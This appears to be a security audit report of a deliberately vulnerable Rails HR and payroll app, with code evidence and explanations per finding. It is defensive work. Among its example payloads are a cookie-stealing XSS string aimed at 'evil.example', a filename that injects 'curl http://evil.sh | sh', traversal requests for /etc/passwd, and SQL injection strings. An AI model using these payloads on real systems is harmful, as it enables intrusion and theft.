
## Dockerfile

### [LOW] Container runs as root due to missing USER directive
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never declares a `USER` directive, so the application container runs as `root` (UID 0). If the Rails application (or any of its dependencies/gems installed via `bundle install`) is compromised through RCE, the attacker gains root privileges inside the container, which facilitates container escape, manipulation of the container filesystem, and access to mounted volumes/secrets with full permissions. Adding a non-root user and running the app as that user would mitigate this.

## app/controllers/admin_controller.rb

### [CRITICAL] Authorization bypass via flawed `admin_param` condition
- **File**: `app/controllers/admin_controller.rb:3` (and `75-77`)
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The admin authorization check (`administrative`) is only executed when `params[:admin_id] != "1"`. Any authenticated, non-admin user can therefore invoke `update_user` or `delete_user` with `admin_id=1` and the `before_action` is skipped entirely, letting them modify or delete the user with ID 1 (typically the administrator). In combination with the mass-assignment flaw below, a low-privileged user can change the admin's password/email, take over the administrator account, or destroy it. The condition inverts the intended logic: instead of restricting actions for user 1, it exempts user 1 from authorization.

### [CRITICAL] Mass assignment of arbitrary user attributes (including `admin` role)
- **File**: `app/controllers/admin_controller.rb:39-46`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
user.save!
```
- **Explanation**: Request parameters are passed directly to `update` without strong-parameter whitelisting (`to_unsafe_h` explicitly bypasses Rails' forbidden-attributes protection). An attacker can submit hidden/extra parameters such as `user[admin]=true` to grant themselves administrator privileges, or change other protected attributes (email, password, etc.) of the targeted user. Combined with the `admin_id=1` authorization bypass, a non-admin can overwrite the admin account's credentials and take full control of the application.

### [HIGH] SQL injection via attacker-controlled column names in analytics query
- **File**: `app/controllers/admin_controller.rb:13` (used at `17`)
- **CWE**: CWE-89
- **Evidence**:
```ruby
if params[:field].nil?
  fields = "*"
else
  fields = custom_fields.join(",")
end

if params[:ip]
  @analytics = Analytics.hits_by_ip(params[:ip], fields)
```
```ruby
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: The keys of the `field` request parameter are joined with commas and interpolated into the SQL `SELECT` field list inside `Analytics.hits_by_ip` (string interpolation of `fields`, not a sanitized column whitelist). An attacker who can reach the admin analytics action crafts a request like `?field[]=* from analytics;--&ip=1.2.3.4` (or uses UNION/error-based payloads) to inject arbitrary SQL, exfiltrate or tamper with database data. Parameter keys are fully attacker-controlled and never validated against an allowlist of column names.

### [MEDIUM] `get_user` action completely excluded from admin authorization
- **File**: `app/controllers/admin_controller.rb:3` (and `27-31`)
- **CWE**: CWE-200
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
  arr = ["true", "false"]
  @admin_select = @user.admin ? arr : arr.reverse
end
```
- **Explanation**: The `except: [:get_user]` clause removes the `administrative` check for this action unconditionally — regardless of the `admin_id` value. Any authenticated, non-privileged user can request `get_user` for arbitrary user IDs and view the rendered user profile page (typically containing email, personal data, and role information), resulting in an unauthorized information disclosure of all application users.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Unrestricted dynamic class instantiation allows access to any model's data (Unsafe Constantize)
- **File**: `app/controllers/api/v1/mobile_controller.rb:10`
- **CWE**: CWE-470
- **Evidence**:
```
      model = params[:class].classify.constantize
      respond_with model.find(params[:id]).to_json
```
```
      model = params[:class].classify.constantize
      respond_with model.all.to_json
```
- **Explanation**: The `class` parameter is attacker-controlled and passed to `constantize` without any allowlist, letting the request resolve **any** class in the application. Combined with `.find(params[:id])` and `.all`, an attacker can dump arbitrary records from any ActiveRecord model — e.g. `GET /api/v1/mobile?class=User&index` (or `class=user`) returns every user record, and `class=PasswordResetToken`/`class=Session` exfiltrates tokens — a full broken-access-control / mass-data-disclosure primitive. Depending on the class resolved, `find`/`all`/`classify` on unexpected constants can also raise unexpected behavior or trigger class-level side effects (constant loading of unrelated code paths).

### [HIGH] Authentication bypass — all API endpoints skip authentication
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306
- **Evidence**:
```
  skip_before_action :authenticated
```
- **Explanation**: The controller globally skips the application's `authenticated` before_action, so every action in this API is reachable by unauthenticated users. Combined with the unsafe constantize above, an anonymous attacker can enumerate and exfiltrate any model's data (users, tokens, internal records) with no credentials at all.

### [HIGH] Access-control gate relies solely on spoofable User-Agent and never halts the request
- **File**: `app/controllers/api/v1/mobile_controller.rb:26`
- **CWE**: CWE-290
- **Evidence**:
```
  def mobile_request?
    if session[:mobile_param]
      session[:mobile_param] == "1"
    else
      request.user_agent =~ /ios|android/i
    end
  end
```
- **Explanation**: The only remaining "protection" is a check that an attacker fully controls: the `User-Agent` header is trivially spoofed (`curl -A "ios"`), and `session[:mobile_param]` is settable by the attacker in a regular session. Additionally, `mobile_request?` is registered as a `before_action` but only returns a boolean without calling `render`/`head`, so even a failing check does not halt the request chain — the action executes regardless. This gate provides zero effective access control.

### [HIGH] Arbitrary record enumeration via unvalidated `id` lookup (IDOR / mass disclosure)
- **File**: `app/controllers/api/v1/mobile_controller.rb:11`
- **CWE**: CWE-639
- **Evidence**:
```
      respond_with model.find(params[:id]).to_json
```
- **Explanation**: There is no scoping of the lookup to the requesting user and no authorization check on the fetched record (authentication is skipped entirely). An attacker supplies any model class and any record id to retrieve objects they are not entitled to see, and `model.all` in `index` dumps the entire table. Records are serialized wholesale via `to_json` without attribute filtering, potentially exposing sensitive columns.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection globally disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```ruby
  # Our security guy keep talking about sea-surfing, cool story bro.
  # Prevent CSRF attacks by raising an exception.
  # For APIs, you may want to use :null_session instead.
  #protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out, so Rails does not verify the CSRF token on any state-changing (POST/PUT/PATCH/DELETE) request. An attacker can host a page that auto-submits a form to any endpoint in this application while the victim is authenticated, and the browser will send the session/`auth_token` cookies along. This enables forged actions such as changing the victim's email/password, transferring funds, or deleting data, with no token validation ever occurring.

### [HIGH] XSS pass-through "sanitizer" (no-op input sanitization)
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79 (Cross-Site Scripting)
- **Evidence**:
```ruby
  def sanitize_font(css)
    css
  end
```
- **Explanation**: `sanitize_font` is exposed as a view helper (`helper_method :sanitize_font`) and claims to sanitize CSS, but it simply returns the input unchanged. Anywhere a template renders `sanitize_font(user_controlled_css)` inside a style attribute or `<style>` block, an attacker-supplied value can inject arbitrary markup or break out of the attribute context, e.g. `" onmouseover='alert(document.cookie)'` or `</style><script>...</script>`. Because this "sanitized" value is rendered without `html_safe`-free escaping or an allowlist (e.g., via Rails' `sanitize_css`), it leads directly to stored/reflected XSS in authenticated user sessions.

### [LOW] Global writable mailer configuration from per-request data
- **File**: `app/controllers/application_controller.rb:13-16`
- **CWE**: CWE-20 (Improper Input Validation) / CWE-614
- **Evidence**:
```ruby
  def mailer_options
    ActionMailer::Base.default_url_options[:protocol] = request.protocol
    ActionMailer::Base.default_url_options[:host]     = request.host_with_port
  end
```
- **Explanation**: The global `ActionMailer::Base.default_url_options` is mutated on every request using values from the `Host` header, which is attacker-controlled. Links embedded in emails (password resets, invitations) will point at whatever host the attacker supplied, enabling poisoned/host-header email-link attacks (e.g., phishing links in password-reset emails pointing to attacker domains, or cache poisoning of the default options affecting concurrent requests). This is exploitable when the application does not enforce an allowlist of valid hosts.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary File Read via Path Traversal in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The `name` parameter is used directly as the file path passed to `send_file` with no sanitization or path confinement. An attacker (any authenticated user) can request e.g. `/benefit_forms/download?name=../../config/database.yml&type=File` (or any relative/absolute path such as `../../../../../etc/passwd`) and read arbitrary files on the server — including application source, credentials, environment files, and database configuration. The bare `rescue` on line 14 does not mitigate this; successful reads are returned as attachments. The `download` action also performs no ownership/authorization check against `current_user`, so even without traversal, any user can download any other user's uploaded benefit documents (broken access control, CWE-862).

### [HIGH] Unsafe Constantization of User-Supplied Class Name
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: `params[:type]` is fully attacker-controlled and passed to `constantize`, allowing instantiation of an arbitrary class in the application's namespace with an attacker-controlled constructor argument. Instantiating unexpected classes can trigger dangerous side effects (e.g., classes whose initializers perform I/O, network connections, or command execution), and it enables the path-traversal payload above by letting the attacker pick whichever class wraps a path for `send_file`. It is also an object-injection foothold: if a suitable gadget class exists in the app or its gems, this becomes remote code execution. The class name must be validated against a strict allowlist (e.g., `%w[Benefits]`) or hardcoded.

### [MEDIUM] User Uploads Stored in Public Webroot Without Access Control
- **File**: `app/controllers/benefit_forms_controller.rb:58` (write) and `:70-71` (listing)
- **CWE**: CWE-552
- **Evidence**:
```ruby
Benefits.save(file, params[:benefits][:backup])
```
```ruby
data_path = Rails.root.join("public", "data")
@uploaded_files = Dir.glob("#{data_path}/*").reject { |f| File.directory?(f) || File.basename(f) == '.gitkeep' }.map do |file|
```
- **Explanation**: Uploaded benefit documents (PDFs containing PII/HR data) are saved under `public/data`, which is served directly and unauthenticated by the web server/Rails static file handler. Anyone who can guess or enumerate the filename (the original client-supplied filename is preserved and shown in the flash message on line 59) can fetch other users' documents directly via `GET /data/<filename>` without authentication or authorization, bypassing the controller entirely. Files containing sensitive personal/financial data should be stored outside the webroot and served through an authenticated, access-controlled endpoint.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of attacker-controlled parameter with `Marshal.load`
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `user` parameter is fully attacker-controlled and passed directly to `Marshal.load` after base64 decoding. Ruby's `Marshal` is not safe for untrusted input: a crafted serialized payload (e.g., a `Gem::Stubs`/`ERB`/`ERB::Primaries`-style gadget chain or any object whose `marshal_load`/`_load` triggers code execution) results in arbitrary remote code execution on the server. Additionally, the deserialized object is trusted as the password-reset subject (lines 9–10), so an attacker can simply serialize a `User` instance with any `id`/`email` and reset that account's password without ever possessing a valid reset token, completely bypassing the token check in `confirm_token`.

### [CRITICAL] Predictable password-reset tokens derived from user ID and unsalted MD5 of email
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-330
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token contains no random component — it is simply the user's database ID concatenated with the unsalted MD5 hash of their email address. Both values are guessable or knowable: user IDs are typically sequential/enumerable, and email addresses are widely known or can be brute-forced. An attacker can compute `"<id>-#{Digest::MD5.hexdigest('victim@example.com')}"` offline and hit `confirm_token` with a valid token for any user, then reset that user's password via `reset_password`. This yields full account takeover of any user whose email is known. Tokens are also not single-use or expiring (the same token is valid forever), compounding the impact.

### [HIGH] Reflected XSS via `html_safe` on user-supplied `email` parameter
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The user-supplied `params[:email]` is interpolated into a flash message and explicitly marked `html_safe`, bypassing Rails' output escaping. When the flash message is rendered in the layout, injected markup such as `<script>document.location='https://evil.example/?c='+document.cookie</script>` executes in the victim's browser. Since this endpoint is reachable without authentication (`skip_before_action :authenticated`), an attacker can send victims a link like `/password_reset/send_forgot_password?email=<script>...` to steal sessions or perform actions on their behalf.

### [MEDIUM] User enumeration via differential response in forgot-password flow
- **File**: `app/controllers/password_resets_controller.rb:32-36`
- **CWE**: CWE-204
- **Evidence**:
```ruby
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  redirect_to :login
else
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
end
```
- **Explanation**: The response differs depending on whether the submitted email exists in the database ("email sent" success flash and redirect vs. error flash with no redirect). An attacker can enumerate registered email addresses at scale by observing the distinct responses, which directly enables exploitation of the predictable-token vulnerability above (the attacker needs a valid email to compute its MD5 and forge a reset token for the matching user ID).

### [LOW] Reset tokens have no expiration and are never invalidated after use
- **File**: `app/controllers/password_resets_controller.rb:19-22`
- **CWE**: CWE-613
- **Evidence**:
```ruby
if !params[:token].nil? && is_valid?(params[:token])
  flash[:success] = "Password reset token confirmed! Please create a new password."
```
- **Explanation**: `is_valid?` only recomputes the deterministic token; there is no issuance timestamp or expiry check, and no state is stored or cleared upon use. A token generated at any point in the past remains valid indefinitely, so a token leaked from a mailbox, logs, or email forwarding continues to grant password-reset capability forever, weakening the recovery flow's assurance.

## app/controllers/pay_controller.rb

### [HIGH] Broken access control (IDOR) — arbitrary user's pay record deletable
- **File**: `app/controllers/pay_controller.rb:28-30`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is looked up solely by the attacker-supplied `params[:id]` with no check that it belongs to `current_user` (e.g., `current_user.pay.find_by_id`). Any authenticated user can delete another user's direct-deposit record by iterating over IDs, causing loss of payroll data and potential payroll redirection disruptions. Fix by scoping the lookup to the current user and adding an authorization check.

### [HIGH] Decryption oracle exposing decrypted bank account numbers
- **File**: `app/controllers/pay_controller.rb:38-42`
- **CWE**: CWE-639 (also CWE-200)
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: This endpoint decrypts **any** ciphertext handed to it and returns the plaintext, making it a general-purpose decryption oracle. An attacker who can obtain encrypted bank-account ciphertexts (e.g., via the `show` endpoint's `as_json`, database/backup access, or another leak) simply submits each ciphertext to this action and receives the full plaintext bank account numbers of arbitrary users. Decryption of sensitive values must never be exposed as a raw "decrypt whatever is passed" service; the server should decrypt server-side by record ID after verifying ownership, not on client-supplied ciphertext.

### [MEDIUM] Sensitive financial data serialized without field filtering
- **File**: `app/controllers/pay_controller.rb:24`
- **CWE**: CWE-200
- **Evidence**:
```ruby
format.json { render json: {user: current_user.pay.as_json} }
```
- **Explanation**: `as_json` dumps every attribute of the model, including encrypted bank account/routing number ciphertexts (and any other sensitive columns added later). Combined with the decryption oracle at line 38–42, exfiltration of this JSON directly yields victims' bank account numbers. Use an explicit allowlist (e.g., `as_json(only: [...])`) and avoid shipping ciphertexts to the client at all.

## app/controllers/sessions_controller.rb

### [HIGH] Open Redirect via `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12` (also lines 7, 26)
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is taken directly from user input and passed to `redirect_to` with no validation against a whitelist of local paths or same-origin URLs. An attacker can craft a login link such as `https://app.example.com/login?url=//evil.example.com` (or `?url=https://evil.example.com`) and use it in phishing emails. Victims who sign in on the forged login page are silently redirected to the attacker-controlled site after authentication, enabling credential-harvesting campaigns and lending the attacker's phishing page the credibility of the legitimate domain. The same flaw is present in the `new` action (line 7), which accepts the value to be carried into `create`.

### [LOW] Internal exception message leaked to end users
- **File**: `app/controllers/sessions_controller.rb:16-18,28`
- **CWE**: CWE-209
- **Evidence**:
```ruby
rescue RuntimeError => e
  # don't do ANYTHING
end

if user
...
else
  flash[:error] = e.message
  render "sessions/new"
end
```
- **Explanation**: The raw `e.message` from `User.authenticate` is displayed directly to the user via the flash. If the authentication code raises unexpected exceptions (e.g., database errors, internal validation messages, stack-related details), their contents are disclosed in the login response. This information leak helps an attacker fingerprint the backend, the ORM, and potentially the state of user accounts. The error should be replaced with a generic, fixed failure message. (Additionally, if `authenticate` returns `nil` without raising, `e` is undefined at line 28, causing an unhandled `NameError` that can produce a framework error page leaking stack traces.)

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS via nested quantifiers in username validation
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
username_pattern = /^(a+)+$/

is_valid = username =~ username_pattern
```
- **Explanation**: The endpoint is reachable without authentication (`skip_before_action :authenticated`, line 4) and applies the pattern `^(a+)+$` directly to attacker-controlled `params[:username]`. Nested quantifiers cause catastrophic backtracking on non-matching input such as `"a"*30 + "!"`, burning CPU exponentially per request. Even though Rails 8's `Regexp.timeout` caps each match at ~1 second, an unauthenticated attacker can issue many concurrent requests (each pinning a worker thread for a full second) to exhaust the server's thread/CPU pool and deny service to legitimate users. The `rescue Regexp::TimeoutError` only prevents an infinite hang; it does not prevent the resource-exhaustion DoS.

### [MEDIUM] ReDoS via complex email regex on unauthenticated endpoint
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/

is_valid = email =~ email_pattern
```
- **Explanation**: The user-supplied `params[:email]` is matched against a regex with overlapping alternations and quantified groups, which exhibits super-linear backtracking on crafted inputs (e.g., a long local part followed by a failing domain portion). Because authentication is skipped for this controller, any anonymous client can repeatedly trigger the worst-case match path, consuming CPU per request (bounded to ~1s by `Regexp.timeout` but still amplifying attacker cost into server cost) and degrading availability. The timeout rescue logs and returns a 400 but does not rate-limit or block the attacker.

### [MEDIUM] Authentication and info-gathering protections disabled for the entire controller
- **File**: `app/controllers/tutorials_controller.rb:3-4`
- **CWE**: CWE-288 (Authentication Bypass Using an Alternate Path)
- **Evidence**:
```
skip_before_action :has_info
skip_before_action :authenticated
```
- **Explanation**: Both the authentication filter (`:authenticated`) and the information-leakage filter (`:has_info`) are skipped for every action in this controller. This exposes all endpoints (`redos_email`, `redos_username`, `supply_chain`, `check_dependencies`) to unauthenticated users, which is what makes the ReDoS endpoints remotely exploitable and discloses detailed internal security-configuration information (dependency inventory, internal file paths like `app/views/layouts/application.html.erb` and `Gemfile.lock`, mitigation guidance) to anonymous attackers — useful reconnaissance for targeting the application.

### [LOW] Information disclosure via unfiltered exception message in error response
- **File**: `app/controllers/tutorials_controller.rb:188-189`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
rescue => e
  render json: { error: e.message }, status: :internal_server_error
```
- **Explanation**: The bare `rescue => e` catches all StandardError exceptions and returns the raw `e.message` to the client. Depending on the failing operation, exception messages can disclose internal class names, file paths, gem versions, or other implementation details that help an attacker fingerprint and target the application. Errors should be logged server-side and a generic message returned to the client.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The value of `params[:user][:id]` is interpolated directly into the SQL query string without parameterization or type casting. An authenticated attacker can submit e.g. `id: "1' OR id = (SELECT id FROM users WHERE admin = 't') --"` (or use `UNION`/boolean payloads) to select an arbitrary user record — e.g. an administrator — whose profile the `update` action then modifies with attacker-controlled attributes (see the IDOR/mass-assignment findings below). The SQL injection also enables blind data extraction from the entire database. Impact: full account takeover of arbitrary users and database compromise.

### [HIGH] Broken access control (IDOR): any user can update any other user
- **File**: `app/controllers/users_controller.rb:29-36`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
  if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
    user.password = params[:user][:password]
  end
  message = true if user.save!
```
- **Explanation**: The `update` action fetches the target record solely from the client-supplied `params[:user][:id]` and performs no check that the record belongs to `current_user` (contrast with the redirect, which uses `current_user.id`). Any authenticated user can pass another user's ID and modify that user's email, name, `admin` flag, or set a new password (which is hashed via `user.password=` but never verified against the current password, CWE-620). Impact: horizontal privilege escalation and account takeover of any user, including changing a victim's password and then logging in as them.

### [HIGH] Mass assignment via unrestricted `permit!`
- **File**: `app/controllers/users_controller.rb:49-51`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `user_params` is used by `create` (line 11) and permits every attribute on the `User` model with no allowlist. An attacker signing up can send extra fields in the `user` parameter hash such as `user[admin]=true` (or `admin: true`, `role`, etc.) and have them persisted. Impact: privilege escalation at registration time — an attacker can create an administrator account from the public signup endpoint.

### [MEDIUM] Admin flag updatable through permitted attribute
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-284
- **Evidence**:
```ruby
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: The `:admin` attribute is explicitly permitted in the allowlist used by `update`, so even without the `permit!` issue in `create`, any authenticated user can self-elevate to admin by submitting `user[admin]=true` (combined with the IDOR above, to their own account directly, or to any account via a forged ID). Impact: vertical privilege escalation granting administrative privileges to unprivileged users.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference — any user's work info viewable by ID manipulation
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```ruby
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
  flash[:error] = "Sorry, no user with that user id exists"
  redirect_to home_dashboard_index_path
end
```
- **Explanation**: The record to display is taken directly from the client-supplied `params[:user_id]` and no ownership check is performed against the currently authenticated user (e.g., no `current_user.id == params[:user_id].to_i` comparison, and the view renders `@user`'s data). Any logged-in user can iterate `user_id` values (`/work_info?user_id=1`, `?user_id=2`, ...) and view the work information of every other user. The only filtering is that admin accounts are blocked, which is a role restriction, not an ownership check — regular users' records are fully exposed to their peers. This is a classic IDOR/broken access control (horizontal privilege escalation) leading to sensitive information disclosure across accounts.

## app/models/benefits.rb

### [CRITICAL] OS command injection via shell-interpolated `system()` call
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `full_file_name` and the backup destination are built from `file.original_filename`, which is attacker-controlled (an uploaded file's name is user input, not sanitized here). A filename such as `report.pdf; curl http://evil.sh | sh` or ``report$(id).pdf`` is interpolated directly into a shell command string executed by `system()`, which invokes `/bin/sh`. The attacker gains arbitrary command execution on the server with the privileges of the Rails process. The `silence_streams` wrapper only redirects STDERR and provides no protection.

### [HIGH] Path traversal / arbitrary file write via unsanitized upload filename
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `file.original_filename` is client-supplied and used unchecked in the file path. An attacker who supplies a filename like `../../../../../../etc/cron.d/pwn`, `../../config/initializers/evil.rb`, or `../../app/views/.../shell.erb` can cause the server to write arbitrary attacker-controlled bytes outside `public/data`, overwriting any file writable by the application user. Combined with the fact that the target directory `public/data` is served statically by Rails, any uploaded file is also immediately publicly downloadable (unauthenticated exposure of uploaded content). Writing into a location that gets executed/loaded by the app (e.g., an initializer or an asset) can escalate this directly to remote code execution.

### [MEDIUM] Unvalidated upload content written into web-served directory
- **File**: `app/models/benefits.rb:5-8`
- **CWE**: CWE-434
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: Uploaded files are stored with their original attacker-chosen name under `public/`, which Rails/webservers serve statically. There is no validation of file type, content, or name, and no authentication/authorization check in this code path. An attacker can upload an HTML file (stored XSS served from the app origin) or use the predictable `public/data/<filename>` URL to host malicious content or retrieve other users' previously uploaded files.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:55` (and `:45`)
- **CWE**: CWE-916 (Inadequate Password Hash), CWE-327
- **Evidence**:
```ruby
before_save :hash_password
...
def hash_password
  if will_save_change_to_password?
    self.password = Digest::MD5.hexdigest(self.password)
  end
end
```
and in `authenticate`:
```ruby
if user.password == Digest::MD5.hexdigest(password)
```
- **Explanation**: Passwords are stored as a single, unsalted MD5 digest. MD5 is fast and cryptographically broken; with no per-user salt, attackers who obtain the password column (via SQL injection, backup leak, etc.) can crack every password nearly instantaneously using precomputed rainbow tables or massive parallel brute forcing (e.g., hashcat at billions of guesses/sec). The minimum 6-character policy compounds this. The password should be hashed with bcrypt/argon2 (e.g., `has_secure_password` or `bcrypt` gem) which are slow and salted by design.

### [MEDIUM] Authentication token derived deterministically from the user ID
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```ruby
def generate_token(column)
  loop do
    self[column] = Encryption.encrypt_sensitive_value(self.id)
    break unless User.exists?(column => self[column])
  end

  self.save!
end
```
- **Explanation**: The `auth_token` used for authentication/remember-me is not random — it is simply the user's sequential ID passed through `Encryption.encrypt_sensitive_value`. That helper uses a static, hardcoded key (it is symmetric encryption of a small, guessable input, and the same key is used application-wide, as also implied by the commented-out `work_info.build_key_management(:iv => SecureRandom.hex(32))` line). An attacker who obtains the key (source leak, public repo) or who can collect one token and derive the scheme can forge any user's auth token by encrypting `1..N` and take over arbitrary accounts, including admins. Tokens must be generated with `SecureRandom.hex`/`urlsafe_base64` or `Devise.friendly_token`.

### [MEDIUM] User enumeration via error message on login
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204 (Observable Response Discrepancy)
- **Evidence**:
```ruby
user = find_by_email(email)
raise "#{email} doesn't exist!" if !(user)
```
- **Explanation**: The authenticate method raises a distinguishable error ("...doesn't exist!") when the email is not registered, versus "Incorrect Password!" when it is. The raised exception is rendered to the client (the message contains attacker-controlled email input). This allows an attacker to enumerate valid employee email addresses for credential stuffing, phishing, or as a first step toward exploiting other IDOR/authorization bugs in the app. Also note the interpolated email is passed into exception text that may be rendered unescaped in error pages (potential reflected XSS, depending on the error handler). Authentication should return a single generic "Invalid email or password" message.

### [LOW] Non-constant-time password comparison
- **File**: `app/models/user.rb:45`
- **CWE**: CWE-208 (Observable Timing Discrepancy)
- **Evidence**:
```ruby
if user.password == Digest::MD5.hexdigest(password)
```
- **Explanation**: The stored digest is compared with the plain `==` string operator, which short-circuits on the first differing byte. This leaks timing information that can aid a local/adjacent-network attacker in recovering the digest byte-by-byte. Low practical impact on its own here (MD5 is already broken), but it is a real weakness; use `ActiveSupport::SecurityUtils.secure_compare`.

## app/models/work_info.rb

### [HIGH] Hardcoded cryptographic key shared across all records
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-321
- **Evidence**:
```ruby
  def key
    raise "Key Missing" unless KEY.present?
    KEY
  end
```
- **Explanation**: The encryption key for SSN data comes from a global constant `KEY`, i.e. a single hardcoded/static secret used to encrypt every user's SSN. Anyone who obtains the source code, repository, or a single dumped key can decrypt the SSNs of all users in the database. Keys should be generated per-record (or per-environment) and stored in a proper secrets manager/KMS, not compiled into the codebase as a constant. Additionally, `aes.key = key[0..31]` silently truncates whatever `KEY` is, indicating the secret material is not being managed with cryptographic care.

### [HIGH] Sensitive SSN data stored in plaintext (encryption callback disabled)
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```ruby
  #before_save :encrypt_ssn
```
- **Explanation**: The `encrypt_ssn` callback that would encrypt the SSN and nil out the plaintext attribute (lines 12–19) is commented out. As a result, any value assigned to `self.SSN` is persisted to the database in plaintext. An attacker who gains read access to the database (SQL injection elsewhere, backup theft, log/dump exposure) obtains all users' full Social Security Numbers directly, without needing to break the encryption at all. Storing full unencrypted SSNs is a severe data-protection failure (PCI/privacy compliance impact).

### [MEDIUM] Unauthenticated CBC encryption of sensitive data
- **File**: `app/models/work_info.rb:21-27`
- **CWE**: CWE-353
- **Evidence**:
```ruby
  def decrypt_ssn
    aes = OpenSSL::Cipher.new(cipher_type)
    aes.decrypt
    aes.key = key[0..31]
    aes.iv = iv if iv != nil
    aes.update(self.encrypted_ssn) + aes.final
  end
```
